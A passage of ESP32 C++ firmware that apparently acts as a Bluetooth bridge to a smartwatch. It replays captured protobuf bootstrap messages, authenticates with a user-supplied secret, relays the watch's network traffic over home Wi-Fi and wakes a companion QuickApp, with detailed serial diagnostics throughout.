        sendEncryptedWatchPb(outgoingSequence, encKey, networkStatusPb, networkStatusPbLength)) {
      Serial.printf("WATCH_R4W_2/92 OK seq=%u\n", static_cast<unsigned>(statusSeq));
    } else {
      Serial.printf("WATCH_R4W_2/92 FAIL seq=%u\n", static_cast<unsigned>(statusSeq));
      mbedtls_platform_zeroize(round4Type23, kRound4Type23Length);
      break;
    }

    vTaskDelay(pdMS_TO_TICKS(6));
    doBootstrap(encKey, outgoingSequence,
                "\x08\x02\x10\x0e\x22\x05\x92\x02\x02\x08\x04", 11,
                "WATCH_R4W_2/14_04_A");

    vTaskDelay(pdMS_TO_TICKS(2));
    doBootstrap(encKey, outgoingSequence,
                "\x08\x02\x10\x02", 4,
                "WATCH_R4W_2/2_A");

    vTaskDelay(pdMS_TO_TICKS(1));
    doBootstrap(encKey, outgoingSequence,
                "\x08\x02\x10\x2c\x22\x07\xaa\x02\x04\x0a\x02\x08\x00", 13,
                "WATCH_R4W_2/44");

    vTaskDelay(pdMS_TO_TICKS(1));
    doBootstrap(encKey, outgoingSequence,
                "\x08\x02\x10\x06\x22\x0a\xa2\x01\x07\x0a\x05\x7a\x68\x5f\x63\x6e", 16,
                "WATCH_R4W_2/6_LANG");

    vTaskDelay(pdMS_TO_TICKS(2));
    doBootstrap(encKey, outgoingSequence,
                "\x08\x05\x10\x0a\x3a\x00", 6,
                "WATCH_R4W_5/10");

    vTaskDelay(pdMS_TO_TICKS(1));
    doBootstrap(encKey, outgoingSequence,
                "\x08\x02\x10\x0e\x22\x05\x92\x02\x02\x08\x02", 11,
                "WATCH_R4W_2/14_02");

    vTaskDelay(pdMS_TO_TICKS(1));
    doBootstrap(encKey, outgoingSequence,
                "\x08\x02\x10\x0e\x22\x05\x92\x02\x02\x08\x04", 11,
                "WATCH_R4W_2/14_04_B");

    vTaskDelay(pdMS_TO_TICKS(5));
    doBootstrap(encKey, outgoingSequence,
                "\x08\x14\x10\x00", 4,
                "WATCH_R4W_20/0");

    vTaskDelay(pdMS_TO_TICKS(3));
    // type23/id3 仅在抓包密钥匹配时发送；解不开就跳过（不消耗序列号，后续消息
    // 仍保持连续）。它是认证后的配置 blob，不发送不会影响 HMAC/身份认证。
    if (haveType23) {
      const uint8_t type23Seq = outgoingSequence;
      if (sendEncryptedWatchPb(outgoingSequence, encKey, round4Type23, kRound4Type23Length)) {
        Serial.printf("WATCH_R4W_23/3 OK seq=%u bytes=%u\n",
                      static_cast<unsigned>(type23Seq),
                      static_cast<unsigned>(kRound4Type23Length));
      } else {
        Serial.printf("WATCH_R4W_23/3 FAIL seq=%u\n", static_cast<unsigned>(type23Seq));
        mbedtls_platform_zeroize(round4Type23, kRound4Type23Length);
        break;
      }
    } else {
      Serial.println("WATCH_R4W_23/3 SKIPPED (no capture key)");
    }

    vTaskDelay(pdMS_TO_TICKS(4));
    doBootstrap(encKey, outgoingSequence,
                "\x08\x08\x10\x34\x52\x31\xe2\x02\x2e"
                "\x0a\x09\x08\x03\x10\x9c\xea\x02\x18\xbc\x77"
                "\x0a\x09\x08\x01\x10\x9c\xea\x02\x18\xbc\x77"
                "\x0a\x0a\x08\x06\x10\xfd\x84\x01\x18\xdc\xe2\x02"
                "\x0a\x0a\x08\x02\x10\x92\xf1\x01\x18\xef\xab\x01", 55,
                "WATCH_R4W_8/52");

    vTaskDelay(pdMS_TO_TICKS(9));
    doBootstrap(encKey, outgoingSequence,
                "\x08\x02\x10\x02", 4,
                "WATCH_R4W_2/2_B");

    mbedtls_platform_zeroize(round4Type23, kRound4Type23Length);

    Serial.println("WATCH_BOOTSTRAP_DONE mode=round4_auth_identity_exact_dynamic_lengths_v6_1");
    uint8_t dataPrefixBudget = 0;
    uint8_t networkFrameBudget = 32;

    // Round-4 post-bootstrap gate:
    // current official phone waits for the watch's initial response batch,
    // then sends 2/109 + 2/2 + 2/2.  After the watch returns 2/109 and
    // the following 2/2 responses, the phone sends 2/110.  type23/id2,
    // channel-8 and DHCP then follow.
    bool r4Seen20 = false;
    uint32_t r4Seen20Ms = 0;
    bool r4WarmExtra2Sent = false;
    uint32_t r4WarmExtra2DueMs = 0;
    uint32_t r4Warm109DueMs = 0;
    uint32_t r4Tx109DueMs = 0; // retained only for existing diagnostics
    bool r4Sent109 = false;
    bool r4Seen109 = false;
    uint32_t r4LiveWatchManualTs = 0;
    uint32_t r4LiveWatchSnapTs = 0;
    bool r4Parsed109State = false;
    uint8_t r4Post109Id2Count = 0;
    uint32_t r4Tx110DueMs = 0;
    bool r4Sent110 = false;
    bool r4Seen23Id2 = false;
    bool r4SawDhcp = false;

    // Round-4 timing-critical gate. Keep Wi-Fi and all nonessential background
    // work OFF until the official 109 -> 110 -> 23/2 -> DHCP transition either
    // succeeds or times out.  This protects both WROOM heap and millisecond
    // scheduling fidelity.
    const uint32_t bootstrapDoneMs = millis();
    constexpr uint32_t kR4GateTimeoutMs = 700;
    bool r4GateActive = true;
    bool wifiStartPending = !ssid.isEmpty() && WiFi.status() != WL_CONNECTED;
    uint32_t r4SlowAckCount = 0;
    uint32_t r4MaxAckUs = 0;
    Serial.printf("WATCH_R4W_FAST_GATE_START branch=210057 timeout_ms=%lu free=%lu largest=%lu\n",
                  static_cast<unsigned long>(kR4GateTimeoutMs),
                  static_cast<unsigned long>(ESP.getFreeHeap()),
                  static_cast<unsigned long>(ESP.getMaxAllocHeap()));

    while (watchBt.connected() && !gWatchBridgeStopRequested) {
      const uint32_t relNowMs = static_cast<uint32_t>(millis() - bootstrapDoneMs);

      // Periodic heap telemetry (every 30 s) so memory headroom is observable
      // during the long-lived bridge session even though this task blocks loop().
      {
        static uint32_t sNextHeapLogMs = 0;
        if (relNowMs >= sNextHeapLogMs) {
          sNextHeapLogMs = relNowMs + 30000u;
          Serial.printf("WATCH_LIVE_HEAP rel_ms=%lu free=%lu largest=%lu min_free=%lu tx_drop=%lu rx=%lu tx=%lu\n",
                        static_cast<unsigned long>(relNowMs),
                        static_cast<unsigned long>(ESP.getFreeHeap()),
                        static_cast<unsigned long>(ESP.getMaxAllocHeap()),
                        static_cast<unsigned long>(ESP.getMinFreeHeap()),
                        static_cast<unsigned long>(gWatchNetworkDroppedPackets),
                        static_cast<unsigned long>(gWatchNetworkRxPackets),
                        static_cast<unsigned long>(gWatchNetworkTxPackets));
        }
      }

      // Exact 21:00:57 post-bootstrap branch:
      //   Watch 20/0
      //     + ~6.8 ms  -> Phone seq15 2/2
      //     + ~25.8 ms -> Phone seq16 2/109
      //     + ~21.4 ms -> Watch 23/2 (before Watch replies to 2/109)
      if (r4GateActive && r4Seen20 && !r4WarmExtra2Sent &&
          r4WarmExtra2DueMs != 0 &&
          static_cast<int32_t>(millis() - r4WarmExtra2DueMs) >= 0) {
        static constexpr uint8_t kR4Id2[] = {0x08,0x02,0x10,0x02};
        const uint32_t txStartedUs = micros();
        const uint8_t seq2 = outgoingSequence;
        r4WarmExtra2Sent = sendEncryptedWatchPb(outgoingSequence, encKey,
                                                kR4Id2, sizeof(kR4Id2));
        const uint32_t txUs = micros() - txStartedUs;
        if (r4WarmExtra2Sent) r4Warm109DueMs = millis() + 26u;
        Serial.printf("WATCH_R4W_GATE_TX rel_ms=%lu 2/2_seq=%u status=%s tx_us=%lu next109_due_rel_ms=%lu\n",
                      static_cast<unsigned long>(millis() - bootstrapDoneMs),
                      static_cast<unsigned>(seq2),
                      r4WarmExtra2Sent ? "OK" : "FAIL",
                      static_cast<unsigned long>(txUs),
                      r4Warm109DueMs ? static_cast<unsigned long>(r4Warm109DueMs - bootstrapDoneMs) : 0ul);
      }

      if (r4GateActive && r4WarmExtra2Sent && !r4Sent109 &&
          r4Warm109DueMs != 0 &&
          static_cast<int32_t>(millis() - r4Warm109DueMs) >= 0) {
        static constexpr uint8_t kR4Id109[] = {0x08,0x02,0x10,0x6d};
        const uint32_t txStartedUs = micros();
        const uint8_t seq109 = outgoingSequence;
        r4Sent109 = sendEncryptedWatchPb(outgoingSequence, encKey,
                                         kR4Id109, sizeof(kR4Id109));
        const uint32_t txUs = micros() - txStartedUs;
        Serial.printf("WATCH_R4W_GATE_TX rel_ms=%lu 2/109_seq=%u status=%s tx_us=%lu expect_23_before_109_reply=true\n",
                      static_cast<unsigned long>(millis() - bootstrapDoneMs),
                      static_cast<unsigned>(seq109),
                      r4Sent109 ? "OK" : "FAIL",
                      static_cast<unsigned long>(txUs));
      }

      // Deliberately DO NOT send 2/110 in this A/B round.
      // During the timing-critical gate, run ONLY SPP/DHCP work. No Wi-Fi,
      // ASR, stream scheduling, mDNS, HTTP, or other application work.
      if (!r4GateActive) {
        // Keep the home-WiFi uplink alive and make sure lwIP's default route
        // points at STA before forwarding watch packets.
        serviceWatchInternetUplink();
        drainWatchNetworkTx(outgoingSequence);
      }

      if (r4GateActive &&
          (r4SawDhcp || static_cast<uint32_t>(millis() - bootstrapDoneMs) >= kR4GateTimeoutMs)) {
        r4GateActive = false;
        Serial.printf("WATCH_R4W_FAST_GATE_END rel_ms=%lu result=%s 20=%u tx109=%u rx109=%u id2count=%u tx110=%u 23=%u dhcp=%u max_ack_us=%lu slow_acks=%lu free=%lu largest=%lu\n",
                      static_cast<unsigned long>(millis() - bootstrapDoneMs),
                      r4SawDhcp ? "SUCCESS" : "TIMEOUT",
                      r4Seen20 ? 1u : 0u, r4Sent109 ? 1u : 0u, r4Seen109 ? 1u : 0u,
                      static_cast<unsigned>(r4Post109Id2Count),
                      r4Sent110 ? 1u : 0u, r4Seen23Id2 ? 1u : 0u, r4SawDhcp ? 1u : 0u,
                      static_cast<unsigned long>(r4MaxAckUs),
                      static_cast<unsigned long>(r4SlowAckCount),
                      static_cast<unsigned long>(ESP.getFreeHeap()),
                      static_cast<unsigned long>(ESP.getMaxAllocHeap()));

        if (wifiStartPending) {
          Serial.printf("WATCH_HEAP_PRE_WIFI rel_ms=%lu free=%lu largest=%lu\n",
                        static_cast<unsigned long>(millis() - bootstrapDoneMs),
                        static_cast<unsigned long>(ESP.getFreeHeap()),
                        static_cast<unsigned long>(ESP.getMaxAllocHeap()));
          WiFi.persistent(false);
          WiFi.setAutoReconnect(true);
          WiFi.mode(WIFI_STA);
          WiFi.begin(ssid.c_str(), wifiPass.c_str());
          gWatchLastWifiBeginMs = millis();
          gWatchWifiRetryFailCount = 1;
          gWatchInternetRouteReady = false;
          wifiStartPending = false;
          Serial.printf("WATCH_WIFI_STA_STARTED_NONBLOCKING rel_ms=%lu free=%lu largest=%lu\n",
                        static_cast<unsigned long>(millis() - bootstrapDoneMs),
                        static_cast<unsigned long>(ESP.getFreeHeap()),
                        static_cast<unsigned long>(ESP.getMaxAllocHeap()));
        }
      }

      // Never let a 250 ms read timeout destroy the Round-4 deadlines.
      const uint32_t sppReadTimeoutMs = r4GateActive ? 2u : 250u;
      if (!readSppV2Frame(frame, sppReadTimeoutMs)) {
        delay(2);
        continue;
      }
      emitWatchRawTrace(frame);
      const size_t encryptedLength = frame.payloadLength;
      const uint8_t rawChannel = frame.payloadLength >= 1 ? (frame.payload[0] & 0x0f) : 0xff;
      const uint8_t rawOpcode = frame.payloadLength >= 2 ? frame.payload[1] : 0xff;
      const size_t dataLength = frame.payloadLength >= 2 ? frame.payloadLength - 2 : 0;
      if (frame.type == 3 && rawChannel != 7 && rawChannel != 10) {
        const uint32_t ackStartedUs = micros();
        const bool ackOk = writeSppV2Frame(1, frame.sequence, nullptr, 0);
        const uint32_t ackUs = micros() - ackStartedUs;
        if (ackUs > r4MaxAckUs) r4MaxAckUs = ackUs;
        if (r4GateActive && ackUs >= 5000u) {
          ++r4SlowAckCount;
          Serial.printf("WATCH_R4_SLOW_ACK rel_ms=%lu seq=%u ok=%s ack_us=%lu\n",
                        static_cast<unsigned long>(millis() - bootstrapDoneMs),
                        static_cast<unsigned>(frame.sequence),
                        ackOk ? "true" : "false",
                        static_cast<unsigned long>(ackUs));
        }
      }
      bool dataDecrypted = false;
      if (frame.type == 3 && dataLength > 0 && rawChannel != 1 && rawOpcode == 2) {
        dataDecrypted = aes128CtrCrypt(decKey, frame.payload + 2, dataLength);
      }
      if (frame.type == 3 && rawChannel == 8 && dataLength > 0) {
        // WROOM-safe diagnostic: print directly, no temporary String/heap allocation.
        const size_t ch8PrefixLength = min(static_cast<size_t>(48), dataLength);
        Serial.printf("WATCH_CH8_RX seq=%u opcode=%u bytes=%u decrypted=%s prefix=",
                      static_cast<unsigned>(frame.sequence),
                      static_cast<unsigned>(rawOpcode),
                      static_cast<unsigned>(dataLength),
                      dataDecrypted ? "true" : "false");
        for (size_t i = 0; i < ch8PrefixLength; ++i) {
          Serial.printf("%02X", frame.payload[2 + i]);
        }
        Serial.println();
      }
      if (dataDecrypted && rawChannel == 3) {
        // Voice/ASR was intentionally removed. Keep the SPP session alive,
        // but never allocate capture buffers, SPIFFS files, decoder state, or
        // a cloud ASR task for ch3 audio.
        static bool voiceAsrDisabledLogged = false;
        if (!voiceAsrDisabledLogged) {
          Serial.println("WATCH_VOICE_ASR_DISABLED ch3_ignored=true");
          voiceAsrDisabledLogged = true;
        }
      }
      if (frame.type == 3 && rawChannel == 7 && dataLength > 0 &&
          (rawOpcode == 1 || (rawOpcode == 2 && dataDecrypted))) {
        const bool dhcpHandled = handleWatchDhcp(frame.payload + 2, dataLength, outgoingSequence);
        if (dhcpHandled && !r4SawDhcp) {
          r4SawDhcp = true;
          Serial.printf("WATCH_R4W_SUCCESS DHCP rel_ms=%lu max_ack_us=%lu slow_acks=%lu\n",
                        static_cast<unsigned long>(millis() - bootstrapDoneMs),
                        static_cast<unsigned long>(r4MaxAckUs),
                        static_cast<unsigned long>(r4SlowAckCount));
        }
        if (!dhcpHandled && !injectWatchNetworkPacket(frame.payload + 2, dataLength)) {
          Serial.printf("WATCH_NETWORK_RX_REJECTED opcode=%u bytes=%u\n",
                        static_cast<unsigned>(rawOpcode), static_cast<unsigned>(dataLength));
        }
      }
      const uint8_t* pb = nullptr;
      size_t pbLength = 0;
      uint32_t pbType = 0xffffffffu, pbId = 0xffffffffu;
      const bool decrypted = decryptWatchPb(frame, decKey, pb, pbLength);
      if (decrypted) {
        protoVarintField(pb, pbLength, 1, pbType);
        protoVarintField(pb, pbLength, 2, pbId);

        if (pbType == 20 && pbId == 0 && !r4Seen20) {
          r4Seen20 = true;
          r4Seen20Ms = millis();
          r4WarmExtra2DueMs = r4Seen20Ms + 7u;
          Serial.printf("WATCH_R4W_GATE_RX 20/0 rel_ms=%lu extra2_due_rel_ms=%lu\n",
                        static_cast<unsigned long>(r4Seen20Ms - bootstrapDoneMs),
                        static_cast<unsigned long>(r4WarmExtra2DueMs - bootstrapDoneMs));
        }
        if (r4Sent109 && pbType == 2 && pbId == 109 && !r4Seen109) {
          r4Seen109 = true;
          r4Parsed109State = parseRound4Id109State(pb, pbLength,
                                                   r4LiveWatchManualTs,
                                                   r4LiveWatchSnapTs);
          Serial.printf("WATCH_R4_GATE_RX 2/109 rel_ms=%lu bytes=%u parsed=%s watch_manual_ts=%lu watch_snap_ts=%lu captured_manual_ts=%lu same_as_capture=%s hex=",
                        static_cast<unsigned long>(millis() - bootstrapDoneMs),
                        static_cast<unsigned>(pbLength),
                        r4Parsed109State ? "true" : "false",
                        static_cast<unsigned long>(r4LiveWatchManualTs),
                        static_cast<unsigned long>(r4LiveWatchSnapTs),
                        static_cast<unsigned long>(1786703622u),
                        r4LiveWatchManualTs == 1786703622u ? "true" : "false");
          for (size_t i = 0; i < pbLength; ++i) Serial.printf("%02X", pb[i]);
          Serial.println();
        } else if (r4Sent109 && r4Seen109 && !r4Sent110 &&
                   pbType == 2 && pbId == 2 && r4Post109Id2Count < 2) {
          ++r4Post109Id2Count;
          Serial.printf("WATCH_R4_GATE_RX 2/2_after109 rel_ms=%lu count=%u bytes=%u\n",
                        static_cast<unsigned long>(millis() - bootstrapDoneMs),
                        static_cast<unsigned>(r4Post109Id2Count),
                        static_cast<unsigned>(pbLength));
          if (r4Post109Id2Count == 2) {
            r4Tx110DueMs = millis() + 10u;
            Serial.printf("WATCH_R4_GATE_110_ARM due_rel_ms=%lu\n",
                          static_cast<unsigned long>(r4Tx110DueMs - bootstrapDoneMs));
          }
        }
        if (pbType == 23 && pbId == 2 && !r4Seen23Id2) {
          r4Seen23Id2 = true;
          Serial.printf("WATCH_R4W_SUCCESS type23/id2 rel_ms=%lu\n",
                        static_cast<unsigned long>(millis() - bootstrapDoneMs));
        }

        // Log unknown protobuf types for reverse-engineering
        if (pbType != 2 && pbType != 10) {
          Serial.printf("WATCH_PB_UNKNOWN type=%lu id=%lu bytes=%u hex=",
                        static_cast<unsigned long>(pbType), static_cast<unsigned long>(pbId),
                        static_cast<unsigned>(pbLength));
          const size_t pbPrefixLength = min(static_cast<size_t>(64), pbLength);
          for (size_t i = 0; i < pbPrefixLength; ++i) Serial.printf("%02X", pb[i]);
          Serial.println();
        }
        if (pbType == 10) {
          Serial.printf("WATCH_NETWORK_CONTROL type=10 id=%lu bytes=%u observed_official_state_machine=true\n",
                        static_cast<unsigned long>(pbId), static_cast<unsigned>(pbLength));
          // Official phone replies type10/id5 to type10/id3
          if (pbId == 3) {
            static const uint8_t kType10Id5Reply[] = {0x08, 0x0a, 0x10, 0x05};
            if (sendEncryptedWatchPb(outgoingSequence, encKey,
                                     kType10Id5Reply, sizeof(kType10Id5Reply))) {
              Serial.println("WATCH_TYPE10_ID3_REPLY type10/id5");
            }
          }
        }
        // Log type=18 but do NOT reply — it's in the Music protobuf family,
        // not a network-config request.  The real DHCP trigger is the
        // post-auth bootstrap sequence (type23/id3 → watch type23/id2).
        if (pbType == 18) {
          Serial.printf("WATCH_PB_OBSERVED type=18 (Music family) id=%lu bytes=%u hex=",
                        static_cast<unsigned long>(pbId), static_cast<unsigned>(pbLength));
          const size_t type18PrefixLength = min(static_cast<size_t>(64), pbLength);
          for (size_t i = 0; i < type18PrefixLength; ++i) Serial.printf("%02X", pb[i]);
          Serial.println();
        }
        if (networkProxyReady && pbType == 2 && pbId == 82) {
          if (sendEncryptedWatchPb(outgoingSequence, encKey, networkStatusPb, networkStatusPbLength)) {
            Serial.println("WATCH_NETWORK_STATUS_SENT capability=2 request_id=82");
          } else {
            Serial.println("WATCH_NETWORK_STATUS_SEND_FAILED request_id=82");
          }
        }
      }
      Serial.printf("WATCH_HOLD_FRAME rel_ms=%lu type=%u seq=%u bytes=%u decrypted=%s pb_type=%lu pb_id=%lu\n",
                    static_cast<unsigned long>(millis() - bootstrapDoneMs),
                    static_cast<unsigned>(frame.type),
                    static_cast<unsigned>(frame.sequence),
                    static_cast<unsigned>(encryptedLength),
                    decrypted ? "true" : "false",
                    static_cast<unsigned long>(pbType),
                    static_cast<unsigned long>(pbId));
      if (frame.type == 3 && frame.payloadLength >= 2 && rawChannel != 1) {
        if (rawChannel == 7 && dataLength > 0 && networkFrameBudget > 0) {
          const size_t networkPrefixLength = min(static_cast<size_t>(24), dataLength);
          const String networkPrefix = hexBytes(frame.payload + 2, networkPrefixLength);
          Serial.printf("WATCH_NETWORK_FRAME opcode=%u bytes=%u ip_version=%u prefix=%s\n",
                        static_cast<unsigned>(rawOpcode), static_cast<unsigned>(dataLength),
                        static_cast<unsigned>(frame.payload[2] >> 4), networkPrefix.c_str());
          --networkFrameBudget;
        }
        if (dataLength <= 8) dataPrefixBudget = 3;
        if (dataLength <= 8 || dataPrefixBudget > 0) {
          const size_t prefixLength = min(static_cast<size_t>(16), dataLength);
          const String prefix = hexBytes(frame.payload + 2, prefixLength);
          Serial.printf("WATCH_DATA_FRAME channel=%u opcode=%u data_bytes=%u prefix=%s data_decrypted=%s\n",
                        static_cast<unsigned>(rawChannel),
                        static_cast<unsigned>(rawOpcode),
                        static_cast<unsigned>(dataLength), prefix.c_str(),
                        dataDecrypted ? "true" : "false");
          if (dataLength > 8 && dataPrefixBudget > 0) --dataPrefixBudget;
        }
      }
    }
    if (gWatchBridgeStopRequested) Serial.println("WATCH_HOLD_STOP_REQUESTED");
    Serial.printf("WATCH_HOLD_DISCONNECTED network_rx=%lu network_tx=%lu network_drop=%lu r4_20=%u r4_tx109=%u r4_rx109=%u r4_id2count=%u r4_tx110=%u r4_23=%u r4_dhcp=%u max_ack_us=%lu slow_acks=%lu\n",
                  static_cast<unsigned long>(gWatchNetworkRxPackets),
                  static_cast<unsigned long>(gWatchNetworkTxPackets),
                  static_cast<unsigned long>(gWatchNetworkDroppedPackets),
                  r4Seen20 ? 1u : 0u, r4Sent109 ? 1u : 0u, r4Seen109 ? 1u : 0u,
                  static_cast<unsigned>(r4Post109Id2Count),
                  r4Sent110 ? 1u : 0u, r4Seen23Id2 ? 1u : 0u, r4SawDhcp ? 1u : 0u,
                  static_cast<unsigned long>(r4MaxAckUs),
                  static_cast<unsigned long>(r4SlowAckCount));
  } while (false);
  watchBt.disconnect(); watchBt.end();
  gWatchRawTraceEnabled = false;
  mbedtls_platform_zeroize(secret, sizeof(secret)); mbedtls_platform_zeroize(phoneNonce, sizeof(phoneNonce)); mbedtls_platform_zeroize(step3, sizeof(step3));
  mbedtls_platform_zeroize(encKey, sizeof(encKey)); mbedtls_platform_zeroize(decKey, sizeof(decKey));
  secretText = "";
}


void drainWatchWakeControlFrames(uint32_t durationMs) {
  const uint32_t deadline = millis() + durationMs;
  SppV2Frame& frame = gSharedSppFrame;
  uint32_t frames = 0;
  while (millis() < deadline) {
    const uint32_t remaining = deadline - millis();
    if (!readSppV2Frame(frame, remaining)) break;
    ++frames;
    if (frame.type == 3) writeSppV2Frame(1, frame.sequence, nullptr, 0);
  }
  if (frames) Serial.printf("WATCH_BRIDGE_WAKE_CONTROL_DRAIN frames=%lu\n", static_cast<unsigned long>(frames));
}

bool sendQuickAppWakePing(const WatchAppInfo& app, uint8_t& sequence,
                          const uint8_t encKey[16], const uint8_t decKey[16],
                          uint8_t* pb, size_t pbCapacity, size_t& pbLength,
                          uint32_t timeoutMs, uint32_t logicalAttempt,
                          const char* stage) {
  char pingJson[256];
  const int pingLength = snprintf(pingJson, sizeof(pingJson),
      "{\"v\":2,\"id\":\"esp32_wake_%lu\",\"timestamp\":%lu,\"type\":\"ping\",\"payload\":{\"from\":\"esp32\",\"protocolVersion\":2}}",
      static_cast<unsigned long>(logicalAttempt), static_cast<unsigned long>(millis()));
  if (pingLength <= 0 || static_cast<size_t>(pingLength) >= sizeof(pingJson) ||
      !buildQuickAppMessage(app, reinterpret_cast<const uint8_t*>(pingJson), static_cast<size_t>(pingLength), pb, pbCapacity, pbLength) ||
      !sendEncryptedWatchPb(sequence, encKey, pb, pbLength)) {
    Serial.printf("WATCH_BRIDGE_WAKE_PING_WRITE_FAILED stage=%s attempt=%lu\n", stage, static_cast<unsigned long>(logicalAttempt));
    return false;
  }

  Serial.printf("WATCH_BRIDGE_WAKE_PING_SENT stage=%s attempt=%lu timeout_ms=%lu\n",
                stage, static_cast<unsigned long>(logicalAttempt), static_cast<unsigned long>(timeoutMs));
  const uint32_t deadline = millis() + timeoutMs;
  SppV2Frame& frame = gSharedSppFrame;
  uint32_t frames = 0, nonData = 0, decryptFail = 0, appParseFail = 0;
  while (millis() < deadline) {
    const uint32_t remaining = deadline - millis();
    if (!readSppV2Frame(frame, remaining)) break;
    ++frames;
    if (frame.type != 3) { ++nonData; continue; }
    writeSppV2Frame(1, frame.sequence, nullptr, 0);
    const uint8_t* incoming = nullptr; size_t incomingLength = 0;
    const uint8_t* content = nullptr; size_t contentLength = 0;
    if (!decryptWatchPb(frame, decKey, incoming, incomingLength)) { ++decryptFail; continue; }
    if (!parseQuickAppMessage(incoming, incomingLength, content, contentLength)) { ++appParseFail; continue; }
    if (containsAscii(content, contentLength, "\"type\":\"pong\"")) {
      Serial.printf("WATCH_BRIDGE_WAKE_PONG stage=%s attempt=%lu frames=%lu\n",
                    stage, static_cast<unsigned long>(logicalAttempt), static_cast<unsigned long>(frames));
      return true;
    }
  }
  Serial.printf("WATCH_BRIDGE_WAKE_PING_TIMEOUT stage=%s attempt=%lu frames=%lu non_data=%lu decrypt_fail=%lu app_parse_fail=%lu buffered=%u queue=%d\n",
                stage, static_cast<unsigned long>(logicalAttempt), static_cast<unsigned long>(frames),
                static_cast<unsigned long>(nonData), static_cast<unsigned long>(decryptFail),
                static_cast<unsigned long>(appParseFail), static_cast<unsigned>(gSppRxBuffered), watchRxAvailable());
  return false;
}

bool wakeQuickAppRobust(const WatchAppInfo& app, uint8_t& sequence,
                        const uint8_t encKey[16], const uint8_t decKey[16],
                        uint8_t* pb, size_t pbCapacity, size_t& pbLength) {
  Serial.println("WATCH_BRIDGE_WAKE_BOOTSTRAP version=7.1 strategy=ping-launch-poll-relaunch");

  // Fast path: after an update the QuickApp may already be resident even if a
  // launch request is unnecessary. Avoid perturbing a healthy app first.
  if (sendQuickAppWakePing(app, sequence, encKey, decKey, pb, pbCapacity, pbLength,
                           2500, 0, "resident")) {
    Serial.println("WATCH_BRIDGE_WAKE_READY path=resident");
    return true;
  }

  constexpr uint8_t kLaunchCycles = 2;
  constexpr uint8_t kPollsPerCycle = 4;
  for (uint8_t cycle = 1; cycle <= kLaunchCycles; ++cycle) {
    Serial.printf("WATCH_BRIDGE_WAKE_LAUNCH cycle=%u/%u\n", static_cast<unsigned>(cycle), static_cast<unsigned>(kLaunchCycles));

    // Serialize status and launch instead of firing both system commands back
    // to back. The old final-acceptance path could leave control responses
    // queued while the newly-installed QuickApp was cold-starting.
    if (!buildQuickAppStatus(app, pb, pbCapacity, pbLength) || !sendEncryptedWatchPb(sequence, encKey, pb, pbLength)) {
      Serial.printf("WATCH_BRIDGE_STATUS_WRITE_FAILED cycle=%u\n", static_cast<unsigned>(cycle));
      return false;
    }
    drainWatchWakeControlFrames(750);

    if (!buildQuickAppLaunch(app, pb, pbCapacity, pbLength) || !sendEncryptedWatchPb(sequence, encKey, pb, pbLength)) {
      Serial.printf("WATCH_BRIDGE_LAUNCH_WRITE_FAILED cycle=%u\n", static_cast<unsigned>(cycle));
      return false;
    }
    drainWatchWakeControlFrames(1250);
    delay(cycle == 1 ? 2500 : 4000);

    for (uint8_t poll = 1; poll <= kPollsPerCycle; ++poll) {
      const uint32_t logicalAttempt = static_cast<uint32_t>(cycle) * 10u + poll;
      if (sendQuickAppWakePing(app, sequence, encKey, decKey, pb, pbCapacity, pbLength,
                               3000, logicalAttempt, cycle == 1 ? "launch" : "relaunch")) {
        Serial.printf("WATCH_BRIDGE_WAKE_READY path=%s cycle=%u poll=%u\n",
                      cycle == 1 ? "launch" : "relaunch", static_cast<unsigned>(cycle), static_cast<unsigned>(poll));
        return true;
      }
      if (poll < kPollsPerCycle) delay(700);
    }
  }

  Serial.println("WATCH_BRIDGE_WAKE_RECOVERY_EXHAUSTED");
  logSppRxParserState("wake_recovery_exhausted");
  return false;
}

void bridgeWatchQuickApp(String target, String secretText, uint8_t benchmarkMode = 0) {
  uint8_t address[6], secret[16]{}, phoneNonce[16]{}, step3[160]{}, encKey[16]{}, decKey[16]{};
  size_t step3Length = 0;
  WatchAppInfo app;
  target.trim(); target.toUpperCase();
  if (!parseWatchAddress(target, address) || !parseSecretHex(secretText, secret)) {
    Serial.println("WATCH_BRIDGE_INVALID_INPUT");
    return;
  }
  Serial.println("WATCH_BRIDGE_BT_INIT_STARTED");
  if (!beginWatchBluetooth("Hoshino-Bridge")) {
    Serial.println("WATCH_BRIDGE_BT_INIT_FAILED");
    mbedtls_platform_zeroize(secret, sizeof(secret));
    return;
  }
  Serial.println("WATCH_BRIDGE_CONNECT_STARTED");
  if (!connectWatchWithSdp(address, "quickapp_bridge")) {
    Serial.println("WATCH_BRIDGE_CONNECT_FAILED");
    watchBt.end();
    mbedtls_platform_zeroize(secret, sizeof(secret));
    return;
  }

  bool authenticated = false;
  do {
    Serial.println("WATCH_BRIDGE_SESSION_STARTED");
    if (!startSppV2Session("WATCH_BRIDGE")) break;
    SppV2Frame& frame = gSharedSppFrame;
    if (!readSppV2Frame(frame, kWatchVersionResponseTimeoutMs) || frame.type != 2 || frame.payloadLength < 1 || frame.payload[0] != 2) { Serial.println("WATCH_BRIDGE_SESSION_RESPONSE_INVALID"); break; }
    esp_fill_random(phoneNonce, sizeof(phoneNonce));
    uint8_t nonceCommand[27] = {0x08, 1, 0x10, 26, 0x1a, 21, 0xf2, 0x01, 18, 0x0a, 16};
    memcpy(nonceCommand + 11, phoneNonce, sizeof(phoneNonce));
    if (!sendSppV2Protobuf(0, nonceCommand, sizeof(nonceCommand))) { Serial.println("WATCH_BRIDGE_NONCE_WRITE_FAILED"); break; }
    const uint8_t* watchNonce = nullptr; const uint8_t* watchHmac = nullptr; size_t watchNonceLength = 0, watchHmacLength = 0;
    const uint32_t nonceDeadline = millis() + kWatchVersionResponseTimeoutMs;
    while (millis() < nonceDeadline) {
      if (!readSppV2Frame(frame, nonceDeadline - millis())) break;
      if (frame.type == 3) writeSppV2Frame(1, frame.sequence, nullptr, 0);
      if (extractWatchNonce(frame, watchNonce, watchNonceLength, watchHmac, watchHmacLength)) break;
    }
    if (!watchNonce || watchNonceLength != 16 || watchHmacLength != 32 || !buildStep3(secret, phoneNonce, watchNonce, watchHmac, step3, step3Length, decKey, encKey)) {
      Serial.println("WATCH_BRIDGE_AUTH_FAILED");
      break;
    }
    if (!sendSppV2Protobuf(1, step3, step3Length)) { Serial.println("WATCH_BRIDGE_AUTH_WRITE_FAILED"); break; }
    const uint32_t authDeadline = millis() + kWatchVersionResponseTimeoutMs;
    while (millis() < authDeadline) {
      if (!readSppV2Frame(frame, authDeadline - millis())) break;
      if (frame.type == 3) writeSppV2Frame(1, frame.sequence, nullptr, 0);
      if (isAuthSuccess(frame)) { authenticated = true; break; }
    }
